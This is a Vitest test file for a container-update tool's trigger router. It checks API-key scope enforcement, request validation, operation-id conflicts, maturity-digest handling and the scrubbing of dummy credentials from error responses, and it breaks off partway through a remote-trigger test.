import { createMockResponse } from '../test/helpers.js';
import * as requestUpdate from '../updates/request-update.js';

const { mockRouter, mockLog, mockGetErrorMessage } = vi.hoisted(() => ({
  mockRouter: { use: vi.fn(), get: vi.fn(), post: vi.fn() },
  mockLog: { info: vi.fn(), warn: vi.fn(), debug: vi.fn() },
  mockGetErrorMessage: vi.fn((error: unknown) =>
    error instanceof Error ? error.message : String(error),
  ),
}));

vi.mock('express', () => ({
  default: { Router: vi.fn(() => mockRouter) },
}));

vi.mock('nocache', () => ({ default: vi.fn(() => 'nocache-middleware') }));

vi.mock('./component', () => ({
  init: vi.fn(() => mockRouter),
}));

vi.mock('../registry', () => ({
  getState: vi.fn(() => ({
    trigger: {},
  })),
}));

const mockGetContainer = vi.hoisted(() => vi.fn());
vi.mock('../store/container.js', () => ({
  getContainer: mockGetContainer,
}));

const mockActionsEnabled = vi.hoisted(() => vi.fn(() => true));
vi.mock('./container-update-dispatch.js', async (importOriginal) => ({
  ...(await importOriginal<typeof import('./container-update-dispatch.js')>()),
  areContainerActionsEnabled: mockActionsEnabled,
}));

vi.mock('../agent', () => ({
  getAgent: vi.fn(),
}));

vi.mock('../log', () => ({
  default: { child: () => mockLog },
}));

vi.mock('../util/error', async (importOriginal) => ({
  ...(await importOriginal<typeof import('../util/error.js')>()),
  getErrorMessage: mockGetErrorMessage,
}));

import * as agent from '../agent/index.js';
import * as registry from '../registry/index.js';
import * as updateOperationStore from '../store/update-operation.js';
import {
  getNotificationSkipsSnapshot,
  recordNotificationSkip,
  resetNotificationSkips,
} from '../triggers/notification-skips.js';
import * as component from './component.js';
import * as triggerRouter from './trigger.js';
import { runTrigger, runTriggerFromController } from './trigger.js';
import { registerTriggerSkipRoutes } from './trigger-skips.js';

const componentInit = vi.mocked(component.init);

async function flushAcceptedUpdateWork() {
  await Promise.resolve();
  await Promise.resolve();
}

function getRemoteTriggerHandler() {
  triggerRouter.init();
  const call = mockRouter.post.mock.calls.find((c) => c[0] === '/:type/:name/:agent');
  return call.at(-1);
}

describe('Trigger Router', () => {
  beforeEach(() => {
    vi.clearAllMocks();
    mockGetErrorMessage.mockImplementation((error: unknown) =>
      error instanceof Error ? error.message : String(error),
    );
    mockGetContainer.mockReturnValue(undefined);
    mockActionsEnabled.mockReturnValue(true);
  });

  describe('init', () => {
    test('should register POST routes for triggers', () => {
      const router = triggerRouter.init();
      expect(router.post).toHaveBeenCalledWith(
        '/:type/:name',
        expect.any(Function),
        expect.any(Function),
      );
      expect(router.post).toHaveBeenCalledWith(
        '/:type/:name/:agent',
        expect.any(Function),
        expect.any(Function),
      );
    });

    test('hands the skip route registrar to the component router', () => {
      triggerRouter.init();
      expect(componentInit).toHaveBeenCalledWith('trigger', undefined, registerTriggerSkipRoutes);
    });
  });

  describe('API key scope, resolved from the trigger type', () => {
    function keyRequest(scopes: string[], params: Record<string, string>) {
      return {
        params,
        body: { id: 'c1' },
        principal: { kind: 'api-key', keyId: 'abcdef012345', name: 'ci', scopes },
      };
    }

    // docker/dockercompose/portainer dispatch a real container update through
    // requestContainerUpdate; command executes a configured host command. All
    // four are actions, so none of them is a test-fire.
    const ACTION_TYPES = ['docker', 'dockercompose', 'portainer', 'command'];

    test.each(ACTION_TYPES)(
      'a triggers:test-only key running a %s trigger gets 403 and dispatches nothing',
      async (triggerType) => {
        const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
        const res = createMockResponse();

        await runTrigger(keyRequest(['triggers:test'], { type: triggerType, name: 'update' }), res);

        expect(res.status).toHaveBeenCalledWith(403);
        expect(res.json).toHaveBeenCalledWith({
          error: 'API key is missing the required scope',
          details: { requiredScope: 'containers:update' },
          code: 'forbidden',
        });
        expect(spy).not.toHaveBeenCalled();
        spy.mockRestore();
      },
    );

    // githubdispatch and gitlabpipeline stay notification providers for label
    // scoping, but they start CI runs under Drydock's own credentials, so a
    // triggers:test key must not be able to fire them.
    const CI_REBUILD_TYPES = ['githubdispatch', 'gitlabpipeline'];

    test.each(CI_REBUILD_TYPES)(
      'a triggers:test-only key running a %s trigger gets 403 and dispatches nothing',
      async (triggerType) => {
        const res = createMockResponse();

        await runTrigger(
          keyRequest(['triggers:test'], { type: triggerType, name: 'rebuild' }),
          res,
        );

        expect(res.status).toHaveBeenCalledWith(403);
        expect(res.json).toHaveBeenCalledWith({
          error: 'API key is missing the required scope',
          details: { requiredScope: 'containers:update' },
          code: 'forbidden',
        });
        expect(mockGetContainer).not.toHaveBeenCalled();
      },
    );

    test.each(CI_REBUILD_TYPES)(
      'the same refusal applies to the agent-qualified %s route, before the agent is resolved',
      async (triggerType) => {
        const handler = getRemoteTriggerHandler();
        const res = createMockResponse();

        await handler(
          keyRequest(['triggers:test'], { type: triggerType, name: 'rebuild', agent: 'agent-1' }),
          res,
        );

        expect(res.status).toHaveBeenCalledWith(403);
        expect(agent.getAgent).not.toHaveBeenCalled();
      },
    );

    test.each(ACTION_TYPES)(
      'the same refusal applies to the agent-qualified %s route, before the agent is resolved',
      async (triggerType) => {
        const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');
        const handler = getRemoteTriggerHandler();
        const res = createMockResponse();

        await handler(
          keyRequest(['triggers:test'], { type: triggerType, name: 'update', agent: 'agent-1' }),
          res,
        );

        expect(res.status).toHaveBeenCalledWith(403);
        expect(spy).not.toHaveBeenCalled();
        // Refusing before the lookup keeps the 404 from naming which agents exist.
        expect(agent.getAgent).not.toHaveBeenCalled();
        spy.mockRestore();
      },
    );

    test('a containers:update key reaches the docker trigger', async () => {
      const res = createMockResponse();

      await runTrigger(keyRequest(['containers:update'], { type: 'docker', name: 'update' }), res);

      expect(res.status).not.toHaveBeenCalledWith(403);
    });

    test('a triggers:test key still reaches a notification trigger', async () => {
      const res = createMockResponse();

      await runTrigger(keyRequest(['triggers:test'], { type: 'slack', name: 'default' }), res);

      expect(res.status).not.toHaveBeenCalledWith(403);
    });

    test('a containers:update key does not inherit the notification test-fire', async () => {
      const res = createMockResponse();

      await runTrigger(keyRequest(['containers:update'], { type: 'slack', name: 'default' }), res);

      expect(res.status).toHaveBeenCalledWith(403);
      expect(res.json).toHaveBeenCalledWith({
        error: 'API key is missing the required scope',
        details: { requiredScope: 'triggers:test' },
        code: 'forbidden',
      });
    });

    test('a session is not gated by either scope', async () => {
      const res = createMockResponse();

      await runTrigger({ params: { type: 'docker', name: 'update' }, body: { id: 'c1' } }, res);

      expect(res.status).not.toHaveBeenCalledWith(403);
    });
  });

  describe('runTrigger', () => {
    test('should return 400 when no container in body', async () => {
      const req = {
        params: { type: 'slack', name: 'default' },
        body: undefined,
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Invalid trigger request body',
        code: 'bad-request',
      });
    });

    test('should return 400 when container id is not a string', async () => {
      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 123 },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Invalid trigger request body',
        code: 'bad-request',
      });
    });

    test('should return 400 when container has agent (remote)', async () => {
      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1', agent: 'remote-agent' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Cannot execute local trigger slack.default on remote container remote-agent.c1',
        code: 'bad-request',
      });
    });

    test('should return 404 when trigger not found', async () => {
      registry.getState.mockReturnValue({ trigger: {} });

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(404);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running trigger slack.default (trigger not found)',
        code: 'not-found',
      });
    });

    test('a manual send clears the recorded skip, a failed one keeps it', async () => {
      resetNotificationSkips();
      recordNotificationSkip('slack.default', 'c1', 'rule-disabled');
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockRejectedValueOnce(new Error('down')),
      };
      registry.getState.mockReturnValue({ trigger: { 'slack.default': mockTrigger } });
      const req = { params: { type: 'slack', name: 'default' }, body: { id: 'c1' } };

      await runTrigger(req, createMockResponse());
      expect(getNotificationSkipsSnapshot()).toHaveLength(1);

      mockTrigger.trigger.mockResolvedValueOnce(undefined);
      await runTrigger(req, createMockResponse());
      expect(getNotificationSkipsSnapshot()).toHaveLength(0);
    });

    test('should run trigger successfully', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(mockTrigger.trigger).toHaveBeenCalledWith(expect.objectContaining({ id: 'c1' }));
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should accept docker update triggers against the stored container state', async () => {
      const mockTrigger = {
        type: 'docker',
        name: 'update',
        trigger: vi.fn().mockResolvedValue(undefined),
        getId: () => 'docker.update',
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });
      mockGetContainer.mockReturnValue({
        id: 'c1',
        name: 'nginx',
        image: { name: 'nginx' },
        updateAvailable: true,
      });

      const req = {
        params: { type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);
      await flushAcceptedUpdateWork();

      expect(mockTrigger.trigger).toHaveBeenCalledWith(
        expect.objectContaining({ id: 'c1', name: 'nginx' }),
        expect.objectContaining({ operationId: expect.any(String) }),
      );
      expect(res.status).toHaveBeenCalledWith(202);
      expect(res.json).toHaveBeenCalledWith({ operationId: expect.any(String) });
    });

    describe('maturity admission from the controller (agent side)', () => {
      const ADMITTED = `sha256:${'a'.repeat(64)}`;
      const INDEX = `sha256:${'c'.repeat(64)}`;

      function arrange() {
        const mockTrigger = {
          type: 'docker',
          name: 'update',
          trigger: vi.fn().mockResolvedValue(undefined),
          getId: () => 'docker.update',
        };
        registry.getState.mockReturnValue({ trigger: { 'docker.update': mockTrigger } });
        const stored = {
          id: 'c1',
          name: 'nginx',
          image: { name: 'nginx' },
          updateAvailable: true,
        };
        mockGetContainer.mockReturnValue(stored);
        const spy = vi
          .spyOn(requestUpdate, 'requestContainerUpdate')
          .mockResolvedValue({ operationId: 'op-1' } as never);
        return { stored, spy };
      }

      test('hands the update request a copy of the stored container carrying the admission', async () => {
        const { stored, spy } = arrange();
        const res = createMockResponse();
        res.locals.maturityAdmission = { digest: ADMITTED };

        await runTrigger({ params: { type: 'docker', name: 'update' }, body: { id: 'c1' } }, res);

        const requested = spy.mock.calls[0][0];
        spy.mockRestore();
        expect(requested).toStrictEqual({ ...stored, maturityAdmission: { digest: ADMITTED } });
        expect(requested).not.toBe(stored);
        expect(stored).not.toHaveProperty('maturityAdmission');
        expect(res.status).toHaveBeenCalledWith(202);
      });

      test('drops an admission that is not a real digest', async () => {
        const { stored, spy } = arrange();
        const res = createMockResponse();
        res.locals.maturityAdmission = { digest: 'latest' };

        await runTrigger({ params: { type: 'docker', name: 'update' }, body: { id: 'c1' } }, res);

        expect(spy.mock.calls[0][0]).toBe(stored);
        spy.mockRestore();
      });

      test('ignores an admission a caller put in the request body', async () => {
        const { stored, spy } = arrange();
        const res = createMockResponse();

        await runTrigger(
          {
            params: { type: 'docker', name: 'update' },
            body: { id: 'c1', maturityAdmission: { digest: ADMITTED } },
          },
          res,
        );

        expect(spy.mock.calls[0][0]).toBe(stored);
        spy.mockRestore();
      });

      test('hands the update request a copy carrying the dispatched digest', async () => {
        const { stored, spy } = arrange();
        const res = createMockResponse();
        res.locals.dispatchedDigest = { digest: ADMITTED, indexDigest: INDEX };

        await runTrigger({ params: { type: 'docker', name: 'update' }, body: { id: 'c1' } }, res);

        const requested = spy.mock.calls[0][0];
        spy.mockRestore();
        expect(requested).toStrictEqual({
          ...stored,
          dispatchedDigest: { digest: ADMITTED, indexDigest: INDEX },
        });
        expect(requested).not.toBe(stored);
        expect(stored).not.toHaveProperty('dispatchedDigest');
      });

      test('carries the dispatched digest next to a maturity admission', async () => {
        const { stored, spy } = arrange();
        const res = createMockResponse();
        res.locals.maturityAdmission = { digest: ADMITTED };
        res.locals.dispatchedDigest = { digest: ADMITTED };

        await runTrigger({ params: { type: 'docker', name: 'update' }, body: { id: 'c1' } }, res);

        const requested = spy.mock.calls[0][0];
        spy.mockRestore();
        expect(requested).toStrictEqual({
          ...stored,
          maturityAdmission: { digest: ADMITTED },
          dispatchedDigest: { digest: ADMITTED },
        });
      });

      test('drops a dispatched digest that is not a real digest', async () => {
        const { stored, spy } = arrange();
        const res = createMockResponse();
        res.locals.dispatchedDigest = { digest: 'latest' };

        await runTrigger({ params: { type: 'docker', name: 'update' }, body: { id: 'c1' } }, res);

        expect(spy.mock.calls[0][0]).toBe(stored);
        spy.mockRestore();
      });

      test('ignores a dispatched digest a caller put in the request body', async () => {
        const { stored, spy } = arrange();
        const res = createMockResponse();

        await runTrigger(
          {
            params: { type: 'docker', name: 'update' },
            body: { id: 'c1', dispatchedDigest: { digest: ADMITTED } },
          },
          res,
        );

        expect(spy.mock.calls[0][0]).toBe(stored);
        spy.mockRestore();
      });
    });

    test.each([runTrigger, runTriggerFromController])(
      'honors a new caller-supplied operationId in %p',
      async (run) => {
        const mockTrigger = {
          type: 'docker',
          name: 'update',
          trigger: vi.fn().mockResolvedValue(undefined),
          getId: () => 'docker.update',
        };
        registry.getState.mockReturnValue({
          trigger: { 'docker.update': mockTrigger },
        });
        mockGetContainer.mockReturnValue({
          id: 'c1',
          name: 'nginx',
          image: { name: 'nginx' },
          updateAvailable: true,
        });
        const spy = vi.spyOn(requestUpdate, 'requestContainerUpdate');

        const req = {
          params: { type: 'docker', name: 'update' },
          body: { id: 'c1', operationId: 'caller-op-uuid' },
        };
        const res = createMockResponse();

        await run(req, res);
        spy.mockRestore();

        expect(res.status).toHaveBeenCalledWith(202);
        // Response operationId should match what was provided
        expect(res.json).toHaveBeenCalledWith({ operationId: 'caller-op-uuid' });
      },
    );

    test.each([
      ['docker', 'in-progress'],
      ['dockercompose', 'succeeded'],
    ])(
      'returns a stored %s agent operation in state %s without looking up inventory',
      async (type, status) => {
        const trigger = { type, name: 'update', trigger: vi.fn() };
        registry.getState.mockReturnValue({ trigger: { [`${type}.update`]: trigger } });
        const lookup = vi.spyOn(updateOperationStore, 'getOperationById').mockReturnValue({
          id: 'retained-update',
          containerId: 'original-id',
          containerName: 'web',
          status,
        } as never);
        try {
          const res = createMockResponse();
          await runTriggerFromController(
            {
              params: { type, name: 'update' },
              body: { id: 'original-id', operationId: 'retained-update' },
            },
            res,
          );
          expect(res.status).toHaveBeenCalledWith(202);
          expect(res.json).toHaveBeenCalledWith({
            operationId: 'retained-update',
            containerId: 'original-id',
            containerName: 'web',
            status,
          });
          expect(mockGetContainer).not.toHaveBeenCalled();
          expect(trigger.trigger).not.toHaveBeenCalled();

          const conflicting = createMockResponse();
          await runTriggerFromController(
            {
              params: { type, name: 'update' },
              body: { id: 'other-id', operationId: 'retained-update' },
            },
            conflicting,
          );
          expect(conflicting.status).toHaveBeenCalledWith(409);
          expect(trigger.trigger).not.toHaveBeenCalled();
        } finally {
          lookup.mockRestore();
        }
      },
    );

    test('should reject a caller-supplied operationId that already exists with 409', async () => {
      const mockTrigger = {
        type: 'docker',
        name: 'update',
        trigger: vi.fn().mockResolvedValue(undefined),
        getId: () => 'docker.update',
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });
      mockGetContainer.mockReturnValue({
        id: 'dup-c1',
        name: 'dup-nginx',
        image: { name: 'nginx' },
        updateAvailable: true,
      });
      // A foreign container already owns this id, so the per-container
      // active-operation gate lets the request through and the id check is
      // what has to stop it.
      const getOperationByIdSpy = vi
        .spyOn(updateOperationStore, 'getOperationById')
        .mockImplementation((id: string) =>
          id === 'duplicate-op-uuid'
            ? ({ id, containerId: 'other-container', status: 'queued' } as never)
            : undefined,
        );

      const res = createMockResponse();
      await runTrigger(
        {
          params: { type: 'docker', name: 'update' },
          body: { id: 'dup-c1', operationId: 'duplicate-op-uuid' },
        },
        res,
      );
      getOperationByIdSpy.mockRestore();

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Update operation id already exists',
        code: 'conflict',
      });
      expect(mockTrigger.trigger).not.toHaveBeenCalled();
    });

    test('should reject body with empty-string operationId (#289)', async () => {
      const req = {
        params: { type: 'docker', name: 'update' },
        body: { id: 'c1', operationId: '' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(400);
    });

    test('should surface UpdateRequestError responses from accepted docker update triggers', async () => {
      const mockTrigger = {
        type: 'docker',
        name: 'update',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });
      mockGetContainer.mockReturnValue({
        id: 'c1',
        name: 'nginx',
        image: { name: 'nginx' },
        updateAvailable: true,
      });
      const spy = vi
        .spyOn(requestUpdate, 'requestContainerUpdate')
        .mockRejectedValueOnce(new requestUpdate.UpdateRequestError(418, 'teapot'));

      const req = {
        params: { type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);
      spy.mockRestore();

      expect(res.status).toHaveBeenCalledWith(418);
      expect(res.json).toHaveBeenCalledWith({ error: 'teapot', code: 'bad-request' });
    });

    test('should return 404 when docker update trigger targets a container missing from the store', async () => {
      const mockTrigger = {
        name: 'update',
        type: 'docker',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'docker.update': mockTrigger },
      });

      const req = {
        params: { type: 'docker', name: 'update' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(404);
      expect(res.json).toHaveBeenCalledWith({ error: 'Container not found', code: 'not-found' });
      expect(mockTrigger.trigger).not.toHaveBeenCalled();
    });

    test('should set default updateKind when missing', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const container = { id: 'c1' };
      const req = {
        params: { type: 'slack', name: 'default' },
        body: container,
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(mockTrigger.trigger).toHaveBeenCalledWith(
        expect.objectContaining({
          updateKind: {
            kind: 'unknown',
            localValue: undefined,
            remoteValue: undefined,
            semverDiff: 'unknown',
          },
        }),
      );
    });

    test('should not override existing updateKind', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const container = {
        id: 'c1',
        updateKind: { kind: 'tag', remoteValue: '2.0', localValue: '1.0', semverDiff: 'major' },
      };
      const req = {
        params: { type: 'slack', name: 'default' },
        body: container,
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(mockTrigger.trigger).toHaveBeenCalledWith(
        expect.objectContaining({
          updateKind: { kind: 'tag', remoteValue: '2.0', localValue: '1.0', semverDiff: 'major' },
        }),
      );
    });

    test('refuses an action trigger run on a container from a file watcher', async () => {
      const commandTrigger = { type: 'command', name: 'deploy', trigger: vi.fn() };
      const dockerTrigger = { type: 'docker', name: 'update', trigger: vi.fn() };
      registry.getState.mockReturnValue({
        trigger: { 'command.deploy': commandTrigger, 'docker.update': dockerTrigger },
      });

      for (const type of ['command', 'docker']) {
        const res = createMockResponse();

        await runTrigger(
          {
            params: { type, name: type === 'docker' ? 'update' : 'deploy' },
            body: { id: 'file-0123456789abcdef01234567' },
          },
          res,
        );

        expect(res.status).toHaveBeenCalledWith(409);
        expect(res.json).toHaveBeenCalledWith({
          error: 'Containers from a file watcher are notification-only',
          code: 'conflict',
        });
      }
      expect(commandTrigger.trigger).not.toHaveBeenCalled();
      expect(dockerTrigger.trigger).not.toHaveBeenCalled();
    });

    test('runs a notification trigger on a container from a file watcher', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({ trigger: { 'slack.default': mockTrigger } });
      const res = createMockResponse();

      await runTrigger(
        {
          params: { type: 'slack', name: 'default' },
          body: { id: 'file-0123456789abcdef01234567' },
        },
        res,
      );

      expect(mockTrigger.trigger).toHaveBeenCalled();
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should return 409 when local trigger targets a temporary rollback container', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockResolvedValue(undefined),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1', name: 'app-old-1234567890' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Cannot update temporary rollback container',
        code: 'conflict',
      });
      expect(mockTrigger.trigger).not.toHaveBeenCalled();
    });

    test('should return 500 when trigger throws', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockRejectedValue(new Error('trigger failed')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running trigger slack.default',
        details: { reason: 'trigger failed' },
        code: 'internal-error',
      });
      expect(mockLog.warn).toHaveBeenCalledWith(expect.stringContaining('trigger failed'));
    });

    test('should stringify non-Error trigger failures in logs', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockRejectedValue(503),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(mockLog.warn).toHaveBeenCalledWith(expect.stringContaining('(503)'));
    });

    test('should use shared getErrorMessage helper for trigger failures', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockRejectedValue({ message: 'trigger failed from object' }),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });
      mockGetErrorMessage.mockReturnValueOnce('shared helper message');

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(mockGetErrorMessage).toHaveBeenCalledWith({ message: 'trigger failed from object' });
      expect(mockLog.warn).toHaveBeenCalledWith(expect.stringContaining('shared helper message'));
    });

    test('should include error details when trigger execution fails', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockRejectedValue(new Error('watcher not found')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running trigger slack.default',
        details: { reason: 'watcher not found' },
        code: 'internal-error',
      });
    });

    test('should omit trigger error details when helper returns empty message', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi.fn().mockRejectedValue(new Error('hidden error')),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });
      mockGetErrorMessage.mockReturnValueOnce('');

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      const responsePayload = res.json.mock.calls[0][0];
      expect(res.status).toHaveBeenCalledWith(500);
      expect(responsePayload.error).toBe('Error when running trigger slack.default');
      expect(responsePayload.details).toBeUndefined();
    });

    test('should scrub credentials embedded in the thrown error message before sending to the client', async () => {
      const mockTrigger = {
        type: 'slack',
        name: 'default',
        trigger: vi
          .fn()
          .mockRejectedValue(
            new Error(
              'Webhook call failed: Authorization: Bearer sk-secret-abc123, POST https://user:hunter2@hooks.example.com/notify timed out',
            ),
          ),
      };
      registry.getState.mockReturnValue({
        trigger: { 'slack.default': mockTrigger },
      });

      const req = {
        params: { type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await runTrigger(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      const responseBody = JSON.stringify(res.json.mock.calls[0][0]);
      expect(responseBody).not.toContain('sk-secret-abc123');
      expect(responseBody).not.toContain('hunter2');
    });
  });

  describe('runRemoteTrigger', () => {
    test('should return 404 when agent not found', async () => {
      agent.getAgent.mockReturnValue(undefined);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'unknown', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(404);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Agent unknown not found',
        code: 'not-found',
      });
    });

    test('should return 400 when no container in body', async () => {
      agent.getAgent.mockReturnValue({ runRemoteTrigger: vi.fn() });

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: undefined,
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Invalid trigger request body',
        code: 'bad-request',
      });
    });

    test('should return 400 when container has no id', async () => {
      agent.getAgent.mockReturnValue({ runRemoteTrigger: vi.fn() });

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { name: 'test' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Invalid trigger request body',
        code: 'bad-request',
      });
    });

    test('should return 400 when container id is not a string', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 123 },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(400);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Invalid trigger request body',
        code: 'bad-request',
      });
      expect(mockAgentClient.runRemoteTrigger).not.toHaveBeenCalled();
    });

    test('should run remote trigger successfully', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(mockAgentClient.runRemoteTrigger).toHaveBeenCalledWith(
        { id: 'c1' },
        'slack',
        'default',
        undefined,
      );
      expect(res.status).toHaveBeenCalledWith(200);
    });

    test('should return 409 when remote trigger targets a temporary rollback container', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockResolvedValue(undefined),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1', name: 'app-old-1234567890' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(409);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Cannot update temporary rollback container',
        code: 'conflict',
      });
      expect(mockAgentClient.runRemoteTrigger).not.toHaveBeenCalled();
    });

    test('should return 500 when remote trigger throws', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockRejectedValue(new Error('remote error')),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running remote trigger slack.default on agent my-agent',
        details: { reason: 'remote error' },
        code: 'internal-error',
      });
      expect(mockLog.warn).toHaveBeenCalledWith(expect.stringContaining('remote error'));
    });

    test('should return generic 500 when remote trigger throws a non-object value', async () => {
      const mockAgentClient = {
        runRemoteTrigger: vi.fn().mockRejectedValue('remote error as string'),
      };
      agent.getAgent.mockReturnValue(mockAgentClient);

      const handler = getRemoteTriggerHandler();
      const req = {
        params: { agent: 'my-agent', type: 'slack', name: 'default' },
        body: { id: 'c1' },
      };
      const res = createMockResponse();

      await handler(req, res);

      expect(res.status).toHaveBeenCalledWith(500);
      expect(res.json).toHaveBeenCalledWith({
        error: 'Error when running remote trigger slack.default on agent my-agent',
        details: { reason: 'remote error as string' },
        code: 'internal-error',
      });
    });

    test('should omit fallback remote error details when helper returns empty message', async () => {
      const mockAgentClient = {
